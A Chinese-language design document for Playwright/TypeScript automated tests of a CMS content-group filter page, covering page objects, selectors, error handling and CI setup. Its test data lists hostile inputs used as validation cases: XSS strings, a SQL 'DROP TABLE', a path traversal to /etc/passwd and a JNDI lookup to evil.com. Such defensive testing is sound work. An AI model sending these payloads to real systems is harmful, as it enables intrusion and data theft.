# 设计文档 - 内容分组管理筛选功能测试

## 概述

本设计文档描述了CMS系统"内容管理-内容分组管理"页面筛选功能的自动化测试实现方案。该测试基于Playwright + TypeScript框架，采用Page Object Model (POM)设计模式，集成Midscene AI能力，实现对筛选功能的全面验证。

### 设计目标

1. 创建可维护的ContentGroupPage页面对象，封装所有筛选相关的交互逻辑
2. 实现智能选择器策略，支持多个备选选择器和AI fallback机制
3. 提供完整的筛选功能测试覆盖，包括输入验证、搜索、清除和重置
4. 建立灵活的测试数据管理机制，支持多种测试场景
5. 集成现有的测试基础设施（BasePage、ConfigManager、ReportManager）

### 技术栈

- **测试框架**: Playwright
- **编程语言**: TypeScript
- **AI能力**: Midscene AI (@midscene/web)
- **设计模式**: Page Object Model (POM)
- **报告生成**: 自定义ReportManager

## 架构

### 整体架构

```mermaid
graph TB
    subgraph "测试层"
        TC[测试用例<br/>content-group-filter.spec.ts]
    end
    
    subgraph "页面对象层"
        CGP[ContentGroupPage]
        LP[LoginPage]
        BP[BasePage]
    end
    
    subgraph "工具层"
        CM[ConfigManager]
        RM[ReportManager]
        LOG[Logger]
        AI[Midscene AI Agent]
    end
    
    subgraph "数据层"
        TD[测试数据配置]
        ENV[环境配置]
    end
    
    TC --> CGP
    TC --> LP
    CGP --> BP
    LP --> BP
    BP --> AI
    BP --> LOG
    TC --> CM
    TC --> RM
    CM --> TD
    CM --> ENV
    
    style CGP fill:#e1f5ff
    style BP fill:#fff4e1
    style AI fill:#ffe1f5
```

### 类层次结构

```mermaid
classDiagram
    class BasePage {
        #page: Page
        #agent: PlaywrightAgent
        #config: TestConfig
        #logger: Logger
        +smartClick(selectors, fallbackAI)
        +smartFill(selectors, value, fallbackAI)
        +aiAct(instruction)
        +aiQuery(question)
        +screenshot(name)
    }
    
    class LoginPage {
        -selectors
        +login(username, password)
        -switchToPasswordLogin()
        -fillCredentials()
    }
    
    class ContentGroupPage {
        -selectors
        +navigateToContentGroup()
        +fillFilter(filterName, value)
        +clickSearch()
        +clickReset()
        +clickClear(filterName)
        +getFilterValue(filterName)
        +getResultCount()
        +validateResults(filterName, expectedValue)
        +waitForResultsUpdate()
    }
    
    BasePage <|-- LoginPage
    BasePage <|-- ContentGroupPage
```

## 组件和接口

### ContentGroupPage 类设计

ContentGroupPage继承自BasePage，负责封装内容分组管理页面的所有交互逻辑。

#### 选择器定义策略

采用多层级选择器策略，每个元素定义多个备选选择器，按优先级排序：

1. **精确选择器**: 基于特定属性（placeholder、name、id）
2. **语义选择器**: 基于文本内容和ARIA属性
3. **结构选择器**: 基于DOM结构和CSS类
4. **通用选择器**: 基于元素类型和位置

```typescript
private readonly selectors = {
  // 导航菜单
  contentManagement: [
    'text=内容管理',
    '[title*="内容管理"]',
    'span:has-text("内容管理")',
    '.menu-item:has-text("内容管理")'
  ],
  
  contentGroupManagement: [
    'text=内容分组管理',
    '[title*="内容分组管理"]',
    'span:has-text("内容分组管理")',
    '.submenu-item:has-text("内容分组管理")'
  ],
  
  // 筛选输入框 - 支持多个筛选字段
  filterInputs: {
    groupName: [
      'input[placeholder*="分组名称"]',
      'input[name*="groupName"]',
      'input[name*="name"]',
      '.filter-item:has-text("分组名称") input',
      'label:has-text("分组名称") + input'
    ],
    groupCode: [
      'input[placeholder*="分组编码"]',
      'input[name*="groupCode"]',
      'input[name*="code"]',
      '.filter-item:has-text("分组编码") input'
    ],
    status: [
      'select[name*="status"]',
      '.filter-item:has-text("状态") select',
      'label:has-text("状态") + select'
    ]
  },
  
  // 清除按钮（输入框内的叉号）
  clearButton: [
    '.ant-input-clear-icon',
    '.el-input__clear',
    '.clear-icon',
    'input + .icon-close',
    '.input-suffix .close'
  ],
  
  // 搜索按钮
  searchButton: [
    'button:has-text("搜索")',
    'button:has-text("查询")',
    'button.search-btn',
    'button[type="submit"]',
    '.filter-actions button:first-child'
  ],
  
  // 重置按钮
  resetButton: [
    'button:has-text("重置")',
    'button:has-text("清空")',
    'button.reset-btn',
    '.filter-actions button:has-text("重置")'
  ],
  
  // 数据列表
  dataTable: [
    'table tbody',
    '.ant-table-tbody',
    '.el-table__body',
    '[role="table"]'
  ],
  
  tableRows: [
    'table tbody tr',
    '.ant-table-tbody tr',
    '.el-table__body tr',
    '[role="row"]'
  ],
  
  // 空数据提示
  emptyData: [
    '.ant-empty',
    '.el-table__empty-text',
    'text=暂无数据',
    '.no-data'
  ]
};
```

#### 核心方法接口

```typescript
/**
 * 导航到内容分组管理页面
 */
async navigateToContentGroup(): Promise<void>

/**
 * 填写筛选项
 * @param filterName 筛选项名称 (groupName, groupCode, status)
 * @param value 筛选值
 * @returns 是否填写成功
 */
async fillFilter(filterName: string, value: string): Promise<boolean>

/**
 * 点击搜索按钮
 * @returns 是否点击成功
 */
async clickSearch(): Promise<boolean>

/**
 * 点击重置按钮
 * @returns 是否点击成功
 */
async clickReset(): Promise<boolean>

/**
 * 点击清除按钮（输入框内的叉号）
 * @param filterName 筛选项名称
 * @returns 是否点击成功
 */
async clickClear(filterName: string): Promise<boolean>

/**
 * 获取筛选项的当前值
 * @param filterName 筛选项名称
 * @returns 当前值
 */
async getFilterValue(filterName: string): Promise<string>

/**
 * 获取结果列表的记录数
 * @returns 记录数
 */
async getResultCount(): Promise<number>

/**
 * 验证筛选结果是否符合条件
 * @param filterName 筛选项名称
 * @param expectedValue 期望值
 * @returns 是否所有结果都符合条件
 */
async validateResults(filterName: string, expectedValue: string): Promise<boolean>

/**
 * 等待结果列表更新
 * @param timeout 超时时间（毫秒）
 */
async waitForResultsUpdate(timeout?: number): Promise<void>

/**
 * 检查清除按钮是否可见
 * @param filterName 筛选项名称
 * @returns 是否可见
 */
async isClearButtonVisible(filterName: string): Promise<boolean>

/**
 * 获取所有筛选项的值
 * @returns 筛选项键值对
 */
async getAllFilterValues(): Promise<Record<string, string>>
```

### 测试数据结构

测试数据通过ConfigManager管理，支持从配置文件加载和动态生成。

```typescript
interface FilterTestData {
  // 有效输入数据
  validInputs: {
    groupName: string[];
    groupCode: string[];
    status: string[];
  };
  
  // 无效输入数据
  invalidInputs: {
    specialChars: string[];
    tooLong: string[];
  };
  
  // 边界值
  boundaryValues: {
    empty: string;
    maxLength: string;
  };
  
  // 预期结果
  expectedResults: {
    [key: string]: {
      filter: Record<string, string>;
      expectedCount?: number;
      shouldContain?: string[];
    };
  };
}
```

配置文件示例（config/test.config.ts）：

```typescript
testData: {
  contentGroupFilter: {
    validInputs: {
      groupName: ['测试分组', '自动化测试', '分组A'],
      groupCode: ['TEST001', 'AUTO002', 'GROUP003'],
      status: ['启用', '禁用']
    },
    invalidInputs: {
      specialChars: ['<script>', 'DROP TABLE', '../../etc/passwd'],
      tooLong: ['A'.repeat(256)]
    },
    boundaryValues: {
      empty: '',
      maxLength: 'A'.repeat(100)
    },
    expectedResults: {
      'searchByGroupName': {
        filter: { groupName: '测试分组' },
        shouldContain: ['测试分组']
      }
    }
  }
}
```

## 数据模型

### 筛选状态模型

```typescript
interface FilterState {
  // 当前筛选条件
  filters: Record<string, string>;
  
  // 结果状态
  resultCount: number;
  hasResults: boolean;
  
  // UI状态
  clearButtonsVisible: Record<string, boolean>;
  isSearching: boolean;
}
```

### 测试执行上下文

```typescript
interface TestContext {
  // 页面对象
  loginPage: LoginPage;
  contentGroupPage: ContentGroupPage;
  
  // 配置
  config: ConfigManager;
  
  // 测试数据
  testData: FilterTestData;
  
  // 执行状态
  isLoggedIn: boolean;
  currentPage: string;
}
```


## 正确性属性

*属性是一个特征或行为，应该在系统的所有有效执行中保持为真——本质上是关于系统应该做什么的形式化陈述。属性作为人类可读规范和机器可验证正确性保证之间的桥梁。*

基于需求文档的验收标准分析，以下是可测试的正确性属性。注意：本需求文档主要关注测试实现本身，大部分验收标准是关于测试套件的实现要求而非被测系统的功能属性。因此，以下属性主要验证测试框架的正确性和被测页面的基本交互行为。

### 属性反思

在分析所有可测试的验收标准后，我发现以下冗余和可合并的属性：

1. **清除按钮相关属性（4.1, 4.2, 4.3）** 可以合并为一个综合属性，测试清除按钮的完整生命周期
2. **重置按钮相关属性（5.1, 5.2, 5.3）** 可以合并为一个综合属性，测试重置功能的完整行为
3. **输入验证属性（2.1, 2.2, 2.3）** 保持独立，因为它们测试不同类型的输入验证

经过反思，最终保留以下独立且有价值的属性：

### 属性 1: 有效文本输入接受

*对于任意*有效的文本字符串，当输入到筛选输入框时，输入框应该接受并正确显示该文本

**验证需求: 2.1**

### 属性 2: 数字类型输入验证

*对于任意*数字输入和任意筛选字段，系统应该根据字段的类型定义一致地接受或拒绝该输入

**验证需求: 2.2**

### 属性 3: 特殊字符处理一致性

*对于任意*包含特殊字符的输入字符串，系统应该以一致的方式处理（接受、转义或拒绝），不应导致系统错误或异常行为

**验证需求: 2.3**

### 属性 4: 筛选结果准确性

*对于任意*筛选条件，返回的数据列表中的每一条记录都应该满足该筛选条件

**验证需求: 3.2**

### 属性 5: 多条件筛选交集

*对于任意*多个筛选条件的组合，返回的结果应该同时满足所有筛选条件（逻辑AND关系）

**验证需求: 3.4**

### 属性 6: 清除按钮完整生命周期

*对于任意*筛选输入框和任意输入内容：
- 当输入框包含内容时，清除按钮应该可见
- 点击清除按钮后，输入框应该被清空
- 输入框清空后，清除按钮应该隐藏
- 点击清除按钮不应该触发数据列表的更新

**验证需求: 4.1, 4.2, 4.3, 4.4**

### 属性 7: 重置功能完整性

*对于任意*筛选条件组合，点击重置按钮后：
- 所有筛选输入框应该被清空
- 所有筛选条件应该恢复到默认值
- 数据列表应该显示未筛选的完整数据

**验证需求: 5.1, 5.2, 5.3**

## 错误处理

### 元素定位失败处理

```typescript
// 智能选择器策略
async findElement(selectors: string[], fallbackAI?: string): Promise<Locator | null> {
  // 1. 尝试所有预定义选择器
  for (const selector of selectors) {
    try {
      const element = this.page.locator(selector).first();
      const isVisible = await element.isVisible({ timeout: 2000 });
      if (isVisible) {
        return element;
      }
    } catch {
      continue;
    }
  }
  
  // 2. 使用AI fallback
  if (fallbackAI) {
    try {
      await this.agent.aiAct(fallbackAI);
      return null; // AI操作成功，无需返回元素
    } catch (error) {
      this.logger.error('AI操作失败', error);
    }
  }
  
  // 3. 记录错误并截图
  await this.screenshot('element-not-found');
  throw new Error(`Element not found with selectors: ${selectors.join(', ')}`);
}
```

### 网络超时处理

```typescript
async waitForResultsUpdate(timeout: number = 10000): Promise<void> {
  try {
    // 等待加载指示器出现
    await this.page.waitForSelector('.loading, .ant-spin', { 
      state: 'visible', 
      timeout: 2000 
    }).catch(() => {
      // 如果没有加载指示器，直接等待固定时间
      this.logger.info('未检测到加载指示器，使用固定等待时间');
    });
    
    // 等待加载指示器消失
    await this.page.waitForSelector('.loading, .ant-spin', { 
      state: 'hidden', 
      timeout 
    }).catch(() => {
      this.logger.warn('加载指示器未消失，继续执行');
    });
    
    // 额外等待确保DOM更新完成
    await this.sleep(500);
    
  } catch (error) {
    this.logger.error('等待结果更新超时', error);
    await this.screenshot('results-update-timeout');
    throw error;
  }
}
```

### 页面加载失败处理

```typescript
async navigateToContentGroup(): Promise<void> {
  try {
    this.logger.info('导航到内容分组管理页面');
    
    // 点击内容管理
    const contentMgmtSuccess = await this.smartClick(
      this.selectors.contentManagement,
      'click on content management menu'
    );
    
    if (!contentMgmtSuccess) {
      throw new Error('Failed to click content management');
    }
    
    await this.sleep(1000);
    
    // 点击内容分组管理
    const groupMgmtSuccess = await this.smartClick(
      this.selectors.contentGroupManagement,
      'click on content group management menu'
    );
    
    if (!groupMgmtSuccess) {
      throw new Error('Failed to click content group management');
    }
    
    // 等待页面加载
    await this.waitForSelector('table, .table, [role="table"]', { 
      timeout: 10000 
    });
    
    await this.sleep(1000);
    
  } catch (error) {
    this.logger.error('导航失败', error);
    await this.screenshot('navigation-failed');
    throw error;
  }
}
```

### 测试失败恢复策略

```typescript
// 在测试用例中使用 afterEach 钩子
test.afterEach(async ({ page }, testInfo) => {
  if (testInfo.status !== 'passed') {
    // 捕获失败截图
    const screenshot = await page.screenshot({ 
      path: `test-results/failures/${testInfo.title}-${Date.now()}.png`,
      fullPage: true 
    });
    
    // 附加到测试报告
    await testInfo.attach('screenshot', { 
      body: screenshot, 
      contentType: 'image/png' 
    });
    
    // 记录页面URL和控制台错误
    console.log('Failed at URL:', page.url());
  }
});
```

### 重试机制

```typescript
// 关键操作使用重试机制
async clickSearchWithRetry(maxRetries: number = 3): Promise<boolean> {
  for (let i = 0; i < maxRetries; i++) {
    try {
      const success = await this.clickSearch();
      if (success) {
        await this.waitForResultsUpdate();
        return true;
      }
    } catch (error) {
      this.logger.warn(`搜索失败，第 ${i + 1} 次重试`, error);
      if (i < maxRetries - 1) {
        await this.sleep(1000);
      }
    }
  }
  
  return false;
}
```

## 测试策略

### 双重测试方法

本项目采用单元测试和基于属性的测试相结合的方法：

#### 单元测试

单元测试专注于：
- **具体示例**: 验证特定输入的预期行为
- **边界情况**: 空值、超长文本、特殊字符等
- **集成点**: 页面导航、登录流程、组件交互
- **错误条件**: 网络超时、元素未找到、无效输入

示例：
```typescript
test('应该能够搜索指定的分组名称', async ({ contentGroupPage }) => {
  await contentGroupPage.fillFilter('groupName', '测试分组');
  await contentGroupPage.clickSearch();
  await contentGroupPage.waitForResultsUpdate();
  
  const hasResults = await contentGroupPage.getResultCount() > 0;
  expect(hasResults).toBe(true);
  
  const isValid = await contentGroupPage.validateResults('groupName', '测试分组');
  expect(isValid).toBe(true);
});
```

#### 基于属性的测试

虽然本项目是UI自动化测试，传统的属性测试库（如fast-check）主要用于单元测试，但我们可以采用属性测试的思想：

- **数据驱动测试**: 使用多组测试数据验证相同的属性
- **随机化测试**: 动态生成测试数据（如时间戳、随机字符串）
- **不变量验证**: 验证操作前后的系统状态不变量

示例：
```typescript
// 使用测试数据集验证属性
const testDataSets = [
  { groupName: '测试分组A', groupCode: 'TEST001' },
  { groupName: '测试分组B', groupCode: 'TEST002' },
  { groupName: '测试分组C', groupCode: 'TEST003' }
];

for (const testData of testDataSets) {
  test(`属性4: 筛选结果准确性 - ${testData.groupName}`, async ({ contentGroupPage }) => {
    // 对于任意筛选条件，所有结果都应该满足该条件
    await contentGroupPage.fillFilter('groupName', testData.groupName);
    await contentGroupPage.clickSearch();
    await contentGroupPage.waitForResultsUpdate();
    
    const isValid = await contentGroupPage.validateResults('groupName', testData.groupName);
    expect(isValid).toBe(true);
  });
}
```

### 测试配置

#### 最小迭代次数

对于数据驱动测试，建议：
- 每个属性至少使用 **5-10组** 不同的测试数据
- 边界值测试至少覆盖 **3个** 边界情况（空值、最小值、最大值）
- 特殊字符测试至少覆盖 **5种** 常见的特殊字符组合

#### 测试标签

每个测试用例应该使用注释标记其对应的设计属性：

```typescript
/**
 * Feature: content-group-filter-testing, Property 4: 筛选结果准确性
 * 验证返回的所有记录都满足筛选条件
 */
test('筛选结果应该符合筛选条件', async ({ contentGroupPage }) => {
  // 测试实现
});
```

### 测试组织结构

```typescript
test.describe('内容分组筛选功能测试', () => {
  
  test.describe('输入验证', () => {
    test('属性1: 应该接受有效文本输入', async () => {});
    test('属性2: 应该根据字段类型验证数字输入', async () => {});
    test('属性3: 应该正确处理特殊字符', async () => {});
    test('边界: 应该拒绝空值输入', async () => {});
    test('边界: 应该限制超长文本', async () => {});
  });
  
  test.describe('搜索功能', () => {
    test('属性4: 筛选结果应该准确', async () => {});
    test('属性5: 多条件筛选应该返回交集', async () => {});
    test('边界: 无匹配结果应该显示空列表', async () => {});
    test('示例: 搜索应该在3秒内完成', async () => {});
  });
  
  test.describe('清除功能', () => {
    test('属性6: 清除按钮生命周期应该正确', async () => {});
  });
  
  test.describe('重置功能', () => {
    test('属性7: 重置应该恢复所有默认值', async () => {});
    test('边界: 空状态下重置应该保持不变', async () => {});
    test('示例: 重置应该在500毫秒内完成', async () => {});
  });
  
});
```

### 测试执行策略

#### 并行执行

```typescript
// playwright.config.ts
export default defineConfig({
  workers: process.env.CI ? 2 : 4, // CI环境使用2个worker，本地使用4个
  fullyParallel: true, // 完全并行执行
});
```

#### 失败重试

```typescript
// playwright.config.ts
export default defineConfig({
  retries: process.env.CI ? 2 : 1, // CI环境重试2次，本地重试1次
});
```

#### 超时配置

```typescript
// playwright.config.ts
export default defineConfig({
  timeout: 60000, // 每个测试60秒超时
  expect: {
    timeout: 10000 // 断言10秒超时
  },
});
```

### 测试报告

测试报告应该包含：

1. **执行摘要**: 总测试数、通过数、失败数、跳过数
2. **属性覆盖**: 每个属性的测试状态
3. **失败详情**: 失败的测试用例、错误信息、截图
4. **性能指标**: 每个测试的执行时间
5. **趋势分析**: 与历史测试结果的对比

使用Playwright内置报告器：

```typescript
// playwright.config.ts
export default defineConfig({
  reporter: [
    ['html', { outputFolder: 'test-results/html-report' }],
    ['json', { outputFile: 'test-results/results.json' }],
    ['junit', { outputFile: 'test-results/junit.xml' }],
    ['list'] // 控制台输出
  ],
});
```

## 实现细节

### ContentGroupPage 完整实现框架

```typescript
import { Page } from 'playwright';
import { PlaywrightAgent } from '@midscene/web/playwright';
import { BasePage } from './BasePage';
import { TestConfig } from '../types/config.types';

export class ContentGroupPage extends BasePage {
  private readonly selectors = {
    // ... (选择器定义见前文)
  };
  
  constructor(page: Page, agent: PlaywrightAgent, config: TestConfig) {
    super(page, agent, config);
  }
  
  async navigateToContentGroup(): Promise<void> {
    // 实现见错误处理章节
  }
  
  async fillFilter(filterName: string, value: string): Promise<boolean> {
    this.logger.info(`填写筛选项: ${filterName} = ${value}`);
    
    const selectors = this.selectors.filterInputs[filterName];
    if (!selectors) {
      throw new Error(`Unknown filter: ${filterName}`);
    }
    
    return await this.smartFill(
      selectors,
      value,
      `fill the ${filterName} filter field with "${value}"`
    );
  }
  
  async clickSearch(): Promise<boolean> {
    this.logger.info('点击搜索按钮');
    return await this.smartClick(
      this.selectors.searchButton,
      'click on the search button'
    );
  }
  
  async clickReset(): Promise<boolean> {
    this.logger.info('点击重置按钮');
    return await this.smartClick(
      this.selectors.resetButton,
      'click on the reset button'
    );
  }
  
  async clickClear(filterName: string): Promise<boolean> {
    this.logger.info(`点击清除按钮: ${filterName}`);
    
    // 先聚焦到输入框，使清除按钮可见
    const selectors = this.selectors.filterInputs[filterName];
    const input = await this.findVisibleElement(selectors);
    if (input) {
      await input.focus();
      await this.sleep(300);
    }
    
    return await this.smartClick(
      this.selectors.clearButton,
      `click on the clear button for ${filterName} input`
    );
  }
  
  async getFilterValue(filterName: string): Promise<string> {
    const selectors = this.selectors.filterInputs[filterName];
    const input = await this.findVisibleElement(selectors);
    
    if (!input) {
      return '';
    }
    
    return await input.inputValue();
  }
  
  async getResultCount(): Promise<number> {
    await this.sleep(500); // 等待DOM更新
    
    const rows = this.page.locator(this.selectors.tableRows[0]);
    return await rows.count();
  }
  
  async validateResults(filterName: string, expectedValue: string): Promise<boolean> {
    const count = await this.getResultCount();
    
    if (count === 0) {
      return false;
    }
    
    // 获取所有行的数据并验证
    const rows = this.page.locator(this.selectors.tableRows[0]);
    
    for (let i = 0; i < count; i++) {
      const row = rows.nth(i);
      const text = await row.textContent();
      
      if (!text || !text.includes(expectedValue)) {
        this.logger.warn(`第 ${i + 1} 行不包含期望值: ${expectedValue}`);
        return false;
      }
    }
    
    return true;
  }
  
  async waitForResultsUpdate(timeout: number = 10000): Promise<void> {
    // 实现见错误处理章节
  }
  
  async isClearButtonVisible(filterName: string): Promise<boolean> {
    // 先聚焦到输入框
    const selectors = this.selectors.filterInputs[filterName];
    const input = await this.findVisibleElement(selectors);
    if (input) {
      await input.focus();
      await this.sleep(300);
    }
    
    return await this.isVisible(this.selectors.clearButton[0], 2000);
  }
  
  async getAllFilterValues(): Promise<Record<string, string>> {
    const values: Record<string, string> = {};
    
    for (const filterName of Object.keys(this.selectors.filterInputs)) {
      values[filterName] = await this.getFilterValue(filterName);
    }
    
    return values;
  }
  
  private async findVisibleElement(selectors: string[]): Promise<any> {
    for (const selector of selectors) {
      try {
        const element = this.page.locator(selector).first();
        const isVisible = await element.isVisible({ timeout: 1000 });
        if (isVisible) {
          return element;
        }
      } catch {
        continue;
      }
    }
    return null;
  }
}
```

### 测试数据管理

在ConfigManager中添加筛选测试数据：

```typescript
// config/test.config.ts
export default {
  // ... 其他配置
  testData: {
    contentGroupFilter: {
      validInputs: {
        groupName: ['测试分组', '自动化测试分组', '分组A', '分组B', '分组C'],
        groupCode: ['TEST001', 'AUTO002', 'GROUP003', 'CODE004', 'TEST005'],
        status: ['启用', '禁用']
      },
      invalidInputs: {
        specialChars: [
          '<script>alert("xss")</script>',
          'DROP TABLE users;',
          '../../etc/passwd',
          '${jndi:ldap://evil.com}',
          '<img src=x onerror=alert(1)>'
        ],
        tooLong: 'A'.repeat(256)
      },
      boundaryValues: {
        empty: '',
        singleChar: 'A',
        maxLength: 'A'.repeat(100)
      },
      expectedResults: {
        searchByGroupName: {
          filter: { groupName: '测试分组' },
          shouldContain: ['测试分组']
        },
        searchByGroupCode: {
          filter: { groupCode: 'TEST001' },
          shouldContain: ['TEST001']
        },
        multipleFilters: {
          filter: { groupName: '测试分组', status: '启用' },
          shouldContain: ['测试分组', '启用']
        }
      }
    }
  }
};
```

### Fixtures 扩展

在fixtures.ts中添加ContentGroupPage：

```typescript
import { test as base } from '@playwright/test';
import { PlaywrightAgent } from '@midscene/web/playwright';
import { LoginPage } from '../src/pages/LoginPage';
import { UserManagementPage } from '../src/pages/UserManagementPage';
import { ContentGroupPage } from '../src/pages/ContentGroupPage';
import { ConfigManager } from '../src/config/ConfigManager';

type TestFixtures = {
  agent: PlaywrightAgent;
  config: ConfigManager;
  loginPage: LoginPage;
  userManagementPage: UserManagementPage;
  contentGroupPage: ContentGroupPage;
};

export const test = base.extend<TestFixtures>({
  agent: async ({ page }, use) => {
    const agent = new PlaywrightAgent(page);
    await use(agent);
  },
  
  config: async ({}, use) => {
    const config = ConfigManager.load('test');
    await use(config);
  },
  
  loginPage: async ({ page, agent, config }, use) => {
    const testConfig = config.get('');
    const loginPage = new LoginPage(page, agent, testConfig);
    await use(loginPage);
  },
  
  userManagementPage: async ({ page, agent, config }, use) => {
    const testConfig = config.get('');
    const userManagementPage = new UserManagementPage(page, agent, testConfig);
    await use(userManagementPage);
  },
  
  contentGroupPage: async ({ page, agent, config }, use) => {
    const testConfig = config.get('');
    const contentGroupPage = new ContentGroupPage(page, agent, testConfig);
    await use(contentGroupPage);
  }
});

export { expect } from '@playwright/test';
```

## 集成与部署

### 与现有基础设施集成

1. **BasePage集成**: ContentGroupPage继承BasePage，复用所有基础功能
2. **ConfigManager集成**: 使用现有的配置管理系统加载测试数据
3. **ReportManager集成**: 使用现有的报告生成系统
4. **Logger集成**: 使用现有的日志系统记录测试步骤

### CI/CD集成

```yaml
# .github/workflows/test.yml
name: Content Group Filter Tests

on:
  push:
    branches: [ main, develop ]
  pull_request:
    branches: [ main ]

jobs:
  test:
    runs-on: ubuntu-latest
    
    steps:
      - uses: actions/checkout@v3
      
      - name: Setup Node.js
        uses: actions/setup-node@v3
        with:
          node-version: '18'
      
      - name: Install dependencies
        run: npm ci
      
      - name: Install Playwright browsers
        run: npx playwright install --with-deps
      
      - name: Run content group filter tests
        run: npx playwright test tests/content-group-filter.spec.ts
        env:
          CI: true
          TEST_BASE_URL: ${{ secrets.TEST_BASE_URL }}
          TEST_USERNAME: ${{ secrets.TEST_USERNAME }}
          TEST_PASSWORD: ${{ secrets.TEST_PASSWORD }}
      
      - name: Upload test results
        if: always()
        uses: actions/upload-artifact@v3
        with:
          name: test-results
          path: test-results/
          retention-days: 30
      
      - name: Upload HTML report
        if: always()
        uses: actions/upload-artifact@v3
        with:
          name: html-report
          path: test-results/html-report/
          retention-days: 30
```

### 本地运行命令

```bash
# 运行所有筛选测试
npx playwright test tests/content-group-filter.spec.ts

# 运行特定测试
npx playwright test tests/content-group-filter.spec.ts -g "属性4"

# 调试模式运行
npx playwright test tests/content-group-filter.spec.ts --debug

# 生成HTML报告
npx playwright show-report test-results/html-report
```

## 维护和扩展

### 添加新的筛选项

1. 在selectors中添加新的筛选项选择器
2. 在测试数据配置中添加新的测试数据
3. 创建对应的测试用例

### 更新选择器

当页面结构变化时：
1. 更新selectors数组中的选择器
2. 保持多个备选选择器以提高稳定性
3. 运行测试验证更新是否有效

### 性能优化

1. 使用并行执行减少总执行时间
2. 合理使用等待时间，避免过度等待
3. 复用登录状态，避免重复登录
4. 使用测试数据缓存减少配置加载时间

